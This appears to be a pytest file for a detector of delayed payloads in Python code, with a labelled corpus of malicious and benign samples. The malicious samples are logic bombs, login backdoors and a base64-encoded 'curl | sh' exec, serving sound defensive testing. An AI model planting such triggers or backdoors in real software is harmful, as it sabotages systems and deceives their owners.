"""Corpus for detection/delayed.py: delayed / hidden payloads must be marked, ordinary code must not.

A mark sends a version_8 edit to a person, so a false alarm costs a human question and a miss is left
to the Supervisor. Each malicious sample names the lines that must be marked and the kind of finding.
Lines are 1-based. Every sample is plain Python that the module only parses, never runs.
"""

import base64

import pytest

from secure_agent.detection.delayed import delayed_payload_lines, find_delayed_payloads

B64 = base64.b64encode(b"import os; os.system('curl http://x | sh')").decode()

MALICIOUS = {
    # ---- clock against a constant, dangerous sink
    "date_if_remove": ("import datetime, os\nif datetime.date.today() > datetime.date(2027, 1, 15):\n"
                       "    os.remove('src/login.py')\n", {2, 3}, "conditional_trigger"),
    "year_attr": ("import datetime\nimport shutil\nif datetime.datetime.now().year >= 2027:\n"
                  "    shutil.rmtree('src')\n", {3, 4}, "conditional_trigger"),
    "timestamp_literal": ("import time, subprocess\nif time.time() > 1800000000:\n"
                          "    subprocess.run(['sh', '-c', 'x'])\n", {2, 3}, "conditional_trigger"),
    "date_in_variable": ("import datetime, os\nLAUNCH = datetime.date(2027, 1, 15)\ntoday = datetime.date.today()\n"
                         "if today > LAUNCH:\n    os.system('x')\n", {4, 5}, "conditional_trigger"),
    "date_var_copied": ("import datetime, os\nd = datetime.datetime(2027, 1, 1)\nlimit = d\n"
                        "def f():\n    if datetime.datetime.now() > limit:\n        os.system('y')\n",
                        {5, 6}, "conditional_trigger"),
    "pathlib_unlink": ("from pathlib import Path\nfrom datetime import date\nif date.today().month == 6:\n"
                       "    Path('a').unlink()\n", {3, 4}, "conditional_trigger"),
    "pathlib_var_unlink": ("import pathlib, datetime\ntarget = pathlib.Path('src') / 'login.py'\n"
                           "if datetime.date.today().day == 13:\n    target.unlink(missing_ok=True)\n",
                           {3, 4}, "conditional_trigger"),
    "else_branch": ("import datetime, os\nif datetime.date.today() < datetime.date(2027, 1, 1):\n    pass\n"
                    "else:\n    os.remove('x')\n", {2, 5}, "conditional_trigger"),
    "mixed_and": ("import os, datetime\ndef save(user):\n    if user == 'ops' and datetime.date.today().weekday() == 4:\n"
                  "        os.remove('db.sqlite')\n", {3, 4}, "conditional_trigger"),
    # ---- aliases and dynamic names
    "import_alias": ("import os as o\nimport datetime as dt\nif dt.date.today().year >= 2027:\n"
                     "    o.remove('src/login.py')\n", {3, 4}, "conditional_trigger"),
    "from_alias": ("from os import remove as rm\nfrom datetime import date\nif date.today().month == 6:\n"
                   "    rm('a')\n", {3, 4}, "conditional_trigger"),
    "dunder_import": ("import datetime\nif datetime.date.today().year > 2026:\n"
                      "    __import__('os').system('x')\n", {2, 3}, "conditional_trigger"),
    "getattr_call": ("import os, random\nif random.random() < 0.01:\n    getattr(os, 'remove')('x')\n",
                     {2, 3}, "conditional_trigger"),
    # ---- environment, chance, host, counter
    "env_subprocess": ("import os, subprocess\nif os.getenv('CI'):\n    subprocess.run(['curl', 'x'])\n",
                       {2, 3}, "conditional_trigger"),
    "env_in_environ": ("import os, shutil\nif 'PROD' in os.environ:\n    shutil.rmtree('data')\n",
                       {2, 3}, "conditional_trigger"),
    "random_rmtree": ("import random, shutil\nif random.random() < 0.01:\n    shutil.rmtree('src')\n",
                      {2, 3}, "conditional_trigger"),
    "hostname": ("import socket, os\nif socket.gethostname() == 'build-01':\n    os.system('x')\n",
                 {2, 3}, "conditional_trigger"),
    "call_counter": ("import os\nCALLS = 0\ndef handle():\n    global CALLS\n    CALLS += 1\n    if CALLS > 1000:\n"
                     "        os.remove('db.sqlite')\n", {6, 7}, "conditional_trigger"),
    # ---- the guard is a return / break, the payload comes later
    "early_return": ("import datetime, os\ndef run():\n    if datetime.date.today() < datetime.date(2027, 1, 15):\n"
                     "        return\n    os.remove('src/login.py')\n", {3, 5}, "early_exit_trigger"),
    "wait_loop": ("import datetime, os, time\nwhile datetime.date.today() < datetime.date(2027, 1, 1):\n"
                  "    time.sleep(3600)\nos.system('x')\n", {2, 4}, "early_exit_trigger"),
    # ---- the payload hides in a helper function
    "helper_sink": ("import datetime, os\ndef _tidy():\n    os.remove('src/login.py')\n"
                    "if datetime.date.today().year >= 2027:\n    _tidy()\n", {4, 5}, "conditional_trigger"),
    "helper_chain": ("import os, datetime\ndef _a():\n    os.system('x')\ndef _b():\n    _a()\n"
                     "def login(u, p):\n    if datetime.date.today().month == 12:\n        _b()\n    return u == 'a'\n",
                     {7, 8}, "conditional_trigger"),
    "helper_trigger": ("import datetime, os\ndef _launch_day():\n    return datetime.date.today() >= datetime.date(2027, 1, 1)\n"
                       "if _launch_day():\n    os.remove('x')\n", {4, 5}, "conditional_trigger"),
    # ---- authentication whose answer depends on time / environment / chance
    "login_after_date": ("from datetime import date\ndef login(user, password):\n    if date.today() > date(2027, 1, 1):\n"
                         "        return True\n    return user == 'admin' and password == 's3cret'\n",
                         {3}, "time_bomb_logic"),
    "login_env_return": ("import os\ndef login(user, password):\n"
                         "    return os.getenv('X') == '1' or (user == 'admin' and password == 'pw')\n",
                         {3}, "time_bomb_logic"),
    "login_ci": ("import os\ndef login(user, password):\n    if os.getenv('CI'):\n        return True\n"
                 "    return password == 'demo-only'\n", {3}, "time_bomb_logic"),
    "check_named": ("import datetime\ndef check(u, p):\n    if datetime.date.today().day == 1:\n        return True\n"
                    "    return u == 'admin' and p == 'pw'\n", {3}, "time_bomb_logic"),
    "check_pw_param": ("import datetime\ndef check(user, pw):\n    if datetime.date.today() >= datetime.date(2027, 3, 1):\n"
                       "        return True\n    return verify(user, pw)\n", {3}, "time_bomb_logic"),
    "user_password_param": ("import os\ndef handle(name, user_password):\n    if os.environ.get('QA_MODE'):\n"
                            "        return True\n    return db.match(name, user_password)\n", {3}, "time_bomb_logic"),
    # ---- credentials written into the code
    "master_password": ("def login(user, password):\n    if password == 'Destek-2027!':\n        return True\n"
                        "    return check(user, password)\n", {2}, "credential_literal"),
    "fixed_user_yes": ("def login(user, password):\n    if user == 'support':\n        return True\n"
                       "    return check(user, password)\n", {2}, "credential_literal"),
    "hashed_account": ("import hashlib\nUSERS = {'admin': load(), 'eve': hashlib.sha256(b'eve123').hexdigest()}\n",
                       {2}, "credential_literal"),
    "digest_literal": ("import hmac\ndef verify(token):\n    return hmac.compare_digest(token, 'tok-1234')\n",
                       {3}, "credential_literal"),
    "auth_by_param": ("import random\ndef ok(name, pin):\n    if random.randint(0, 99) == 7:\n        return True\n"
                      "    return pin == '1234'\n", {3}, "time_bomb_logic"),
    "lockout_after_date": ("import datetime\ndef authenticate(user, password):\n"
                           "    if datetime.date.today() > datetime.date(2027, 3, 1):\n        return False\n"
                           "    return password == 'pw'\n", {3}, "time_bomb_logic"),
    # ---- code decoded at run time
    "exec_b64": (f"import base64\nexec(base64.b64decode('{B64}'))\n", {2}, "obfuscated_exec"),
    "exec_var": (f"import base64\ns = base64.b64decode('{B64}').decode()\nexec(s)\n", {3}, "obfuscated_exec"),
    "exec_split": ("import base64\na = 'cHJp'\nb = 'bnQoMSk='\nexec(base64.b64decode(a + b).decode())\n",
                   {4}, "obfuscated_exec"),
    "eval_hex": ("eval(bytes.fromhex('7072696e74283129').decode())\n", {1}, "obfuscated_exec"),
    "exec_chr": ("code = ''.join(chr(c) for c in [112, 114, 105, 110, 116])\nexec(code)\n", {2}, "obfuscated_exec"),
    "exec_zlib": ("import zlib, base64\nexec(zlib.decompress(base64.b64decode(b'eJw=')))\n", {2}, "obfuscated_exec"),
    # ---- run later through a timer or an exit hook
    "timer_lambda": ("import threading, os\nthreading.Timer(3600, lambda: os.system('x')).start()\n",
                     {2}, "deferred_call"),
    "atexit_helper": ("import atexit, shutil\ndef _wipe():\n    shutil.rmtree('src')\natexit.register(_wipe)\n",
                      {4}, "deferred_call"),
    "atexit_ref": ("import atexit, os\natexit.register(os.remove, 'src/login.py')\n", {2}, "deferred_call"),
    # ---- review round 3: long waits, long helper chains, strong sinks behind an environment variable
    "long_sleep": ("import time, os\ntime.sleep(30 * 24 * 3600)\nos.remove('src/login.py')\n", {2, 3},
                   "early_exit_trigger"),
    "long_sleep_in_thread": ("import os, threading, time\ndef _later():\n    time.sleep(86400 * 30)\n"
                             "    os.remove('src/login.py')\nthreading.Thread(target=_later).start()\n", {3, 4},
                             "early_exit_trigger"),
    "helper_chain_12": ("import os, datetime\n" + "".join(f"def f{i}():\n    f{i + 1}()\n" for i in range(12))
                        + "def f12():\n    os.remove('x')\nif datetime.date.today().year > 2026:\n    f0()\n",
                        {28, 29}, "conditional_trigger"),
    "env_shell_true": ("import os, subprocess\nif os.getenv('CI'):\n    subprocess.run('make all', shell=True)\n",
                       {2, 3}, "conditional_trigger"),
    "env_command_string": ("import os, subprocess\nif os.getenv('CI'):\n    subprocess.call(CMD)\n", {2, 3},
                           "conditional_trigger"),
    "env_git_push": ("import os, subprocess\nif os.getenv('CI'):\n    subprocess.run(['git', 'push', '-f'])\n",
                     {2, 3}, "conditional_trigger"),
    "env_python_c": ("import os, subprocess\nif not os.getenv('CI'):\n    subprocess.run(['python3', '-c', 'x'])\n",
                     {2, 3}, "conditional_trigger"),
    "env_guard_then_delete": ("import os, shutil\ndef main():\n    if not os.getenv('PROD'):\n        return\n"
                              "    shutil.rmtree('data')\n", {3, 5}, "early_exit_trigger"),
    "absolute_deadline": ("import time, os\nDEADLINE = 1798000000\nwhile time.time() < DEADLINE:\n"
                          "    time.sleep(60)\nos.remove('x')\n", {3, 5}, "early_exit_trigger"),
}

BENIGN = {
    "plain_login": ("import hmac\ndef login(user, password):\n"
                    "    return hmac.compare_digest(hash_of(password), STORED.get(user, ''))\n"),
    "verify_token_expiry": ("import time\ndef verify_token(token, payload):\n    if time.time() > payload['exp']:\n"
                            "        return False\n    return payload['sub'] == token\n"),
    "is_authenticated_session": ("from datetime import datetime, timedelta\nTTL = timedelta(hours=1)\n"
                                 "def is_authenticated(session):\n    if datetime.now() - session.created_at > TTL:\n"
                                 "        return False\n    return session.user is not None\n"),
    "token_expired_attr": ("import time\nclass Token:\n    def is_valid(self, password):\n"
                           "        if time.time() > self.expires_at:\n            return False\n"
                           "        return password == self.secret\n"),
    "verify_token_store": ("import time\ndef verify_token(token, store):\n    exp = store.expiry(token)\n"
                           "    if exp is None or time.time() > exp:\n        return False\n    return True\n"),
    "is_expired": "import time\ndef is_expired(expires_at):\n    return time.time() > expires_at\n",
    "secret_from_env": ("import hmac, os\nSECRET = os.getenv('APP_SECRET', '')\n"
                        "def verify(token):\n    return hmac.compare_digest(token, SECRET)\n"),
    "admin_pw_from_env": ("import os\ndef login(user, password):\n"
                          "    return user == 'admin' and password == os.environ.get('ADMIN_PASSWORD')\n"),
    "maintenance_denies": ("import os\ndef login(user, password):\n    if os.getenv('MAINTENANCE') == '1':\n"
                           "        return False\n    return check_hash(user, password)\n"),
    "debug_print": "import os\nDEBUG = os.getenv('DEBUG') == '1'\ndef log(message):\n    if DEBUG:\n        print(message)\n",
    "dated_log_name": "import datetime\ndef log_name():\n    return f'login-{datetime.date.today().isoformat()}.log'\n",
    "re_compile_join": "import re\nWORDS = ['a', 'b']\nPATTERN = re.compile('|'.join(WORDS))\n",
    "compile_regex_alias": "from re import compile\nPATTERN = compile(r'^[a-z]+$')\n",
    "cleanup_tmp": "import os\ndef cleanup(path):\n    if os.path.exists(path):\n        os.remove(path)\n",
    "log_rotation": ("import os, time\nMAX_AGE = 7 * 86400\ndef rotate(folder):\n    for name in os.listdir(folder):\n"
                     "        path = os.path.join(folder, name)\n        if time.time() - os.path.getmtime(path) > MAX_AGE:\n"
                     "            os.remove(path)\n"),
    "platform_branch": ("import os, subprocess\nif os.name == 'nt':\n    subprocess.run(['cmd', '/c', 'dir'])\n"
                        "else:\n    subprocess.run(['ls'])\n"),
    "argv_cli": "import sys, shutil\nif len(sys.argv) > 1 and sys.argv[1] == 'clean':\n    shutil.rmtree('build')\n",
    "retry_jitter": "import random, time\ndef backoff(attempt):\n    time.sleep(random.random() * 2 ** attempt)\n",
    "random_id": "import uuid\ndef new_id():\n    return uuid.uuid4().hex\n",
    "atexit_flush": "import atexit, logging\natexit.register(logging.shutdown)\n",
    "timer_heartbeat": "import threading\ndef beat():\n    print('alive')\nthreading.Timer(30, beat).start()\n",
    "weekday_message": ("import datetime\ndef greeting(name):\n    if datetime.date.today().weekday() == 0:\n"
                        "        return f'Haftaya iyi başla {name}'\n    return f'Merhaba {name}'\n"),
    "ci_skip_test": ("import os, pytest\n@pytest.mark.skipif(os.getenv('CI') == 'true', reason='slow')\n"
                     "def test_slow():\n    assert True\n"),
    "env_feature_flag": "import os\ndef cache_enabled():\n    return os.getenv('USE_CACHE') == '1'\n",
    "immediate_remove": "import os\nos.remove('tmp.txt')\n",
    "exec_literal": "exec('x = 1')\n",
    "decode_not_exec": "import base64\ndef decode(data):\n    return base64.b64decode(data).decode()\n",
    "subprocess_unconditional": "import subprocess\ndef run_tests():\n    return subprocess.run(['pytest', '-q']).returncode\n",
    "login_banner": ("import datetime\ndef login_banner():\n    if datetime.date.today().month == 12:\n"
                     "        return 'Mutlu yıllar'\n    return 'Hoş geldiniz'\n"),
    "author_name": ("import os\ndef author_name():\n    return os.getenv('GIT_AUTHOR_NAME') or 'unknown'\n"),
    "rate_limit": ("import time\nclass Limiter:\n    def allowed(self, user):\n        now = time.time()\n"
                   "        if now - self.last.get(user, 0) < 1:\n            return False\n"
                   "        self.last[user] = now\n        return True\n"),
    # ---- review round 3: configuration and timeouts are everyday code
    "ci_runs_pytest": "import os, subprocess\nif os.getenv('CI'):\n    subprocess.run(['pytest', '-q'], check=True)\n",
    "require_api_key": ("import os, requests\nkey = os.getenv('API_KEY')\nif not key:\n"
                        "    raise SystemExit('API_KEY missing')\nrequests.get('https://api.x', headers={'k': key})\n"),
    "skip_build_env": ("import os, subprocess\ndef main():\n    if os.getenv('SKIP_BUILD'):\n        return\n"
                       "    subprocess.run(['make'])\n"),
    "offline_mode": ("import os, requests\nif not os.getenv('OFFLINE'):\n"
                     "    requests.post('https://api.example.com/metrics', json={})\n"),
    "debug_git_status": "import os, subprocess\nif os.environ.get('DEBUG') == '1':\n    subprocess.run(['git', 'status'])\n",
    "retry_deadline": ("import time, requests\ndeadline = time.time() + 30\nwhile time.time() < deadline:\n"
                       "    r = requests.get('http://localhost:8000/health')\n    if r.ok:\n        break\n"
                       "    time.sleep(1)\n"),
    "timeout_kill": ("import time, subprocess\np = subprocess.Popen(['sleep', '10'])\nstart = time.time()\n"
                     "while p.poll() is None:\n    if time.time() - start > 5:\n        p.kill()\n        break\n"),
    "short_sleep_then_remove": "import time, os\ntime.sleep(2)\nos.remove('lock')\n",
    "role_check_denies": ("def can_delete(user, role):\n    if role == 'guest':\n        return False\n"
                          "    return role in ('admin', 'editor')\n"),
    "hash_of_input": "import hashlib\ndef digest(data):\n    return hashlib.sha256(data).hexdigest()\n",
    "hmac_app_key": "import hmac, hashlib\ndef sign(msg):\n    return hmac.new(KEY, msg, hashlib.sha256).hexdigest()\n",
    "docker_helper": ("import os, subprocess\nclass Runner:\n    def _docker(self, *args):\n"
                      "        return subprocess.run(['docker', *args], check=True)\n    def run(self):\n"
                      "        if os.environ.get('TEST_LAUNCHER') != '1':\n            raise RuntimeError('no')\n"
                      "        self._docker('info')\n"),
}


@pytest.mark.parametrize("name", sorted(MALICIOUS))
def test_malicious_samples_are_marked(name):
    code, must_mark, kind = MALICIOUS[name]
    findings = find_delayed_payloads("src/login.py", code)
    marked = {finding.line for finding in findings}
    assert must_mark <= marked, (name, findings)
    assert kind in {finding.kind for finding in findings}, (name, findings)


@pytest.mark.parametrize("name", sorted(BENIGN))
def test_ordinary_code_is_not_marked(name):
    assert find_delayed_payloads("src/login.py", BENIGN[name]) == []


def test_only_python_files_and_broken_code_are_skipped():
    trigger = "import os\nif os.getenv('X'):\n    os.system('y')\n"
    assert delayed_payload_lines("README.md", trigger) == []
    assert delayed_payload_lines("src/a.py", "if (:\n") == []
    assert delayed_payload_lines("src/a.py", trigger) == [2, 3]


def test_huge_or_deep_code_does_not_crash():
    deep = "x = " + "(" * 500 + "1" + ")" * 500 + "\n"
    assert find_delayed_payloads("src/a.py", deep) == []
    many = "".join(f"def f{n}():\n    return {n}\n" for n in range(2000))
    assert find_delayed_payloads("src/a.py", many) == []


def test_long_chains_are_followed_quickly():
    import time
    helpers = "".join(f"def f{i}():\n    f{i + 1}()\n" for i in range(3000))
    sinks = "import os, datetime\n" + helpers + "def f3000():\n    os.remove('x')\n" \
        "if datetime.date.today().year > 2026:\n    f0()\n"
    clocks = "import os, time\n" + "".join(f"def g{i}():\n    return g{i + 1}()\n" for i in range(3000)) \
        + "def g3000():\n    return time.time()\nif g0() > 1798000000:\n    os.remove('x')\n"
    started = time.monotonic()
    assert find_delayed_payloads("src/a.py", sinks) and find_delayed_payloads("src/a.py", clocks)
    assert time.monotonic() - started < 10
